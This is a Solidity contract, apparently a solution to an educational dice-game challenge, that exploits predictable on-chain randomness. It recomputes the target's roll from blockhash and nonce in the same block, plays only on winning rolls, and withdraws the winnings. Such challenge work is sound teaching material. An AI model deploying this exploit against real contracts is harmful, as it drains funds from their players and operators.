pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error EthTransferFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////
    
    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////
    
    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predicts the next dice roll and only plays when it is a winner
    function riggedRoll() external {
        uint256 required = 0.002 ether;
        uint256 available = address(this).balance;
        if (available < required) revert NotEnoughETH(required, available);

        // Same inputs as DiceGame.rollTheDice(). Both calls run in the same block, so the result is identical
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        console.log("\t", "   Rigged Roll prediction:", roll);

        if (roll > 5) revert NotWinningRoll(roll);
        diceGame.rollTheDice{ value: required }();
    }

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = _addr.call{ value: _amount }("");
        if (!success) revert EthTransferFailed(_addr, _amount);
    }

    /// @notice Accepts funding and the prize paid out by DiceGame
    receive() external payable {}
}
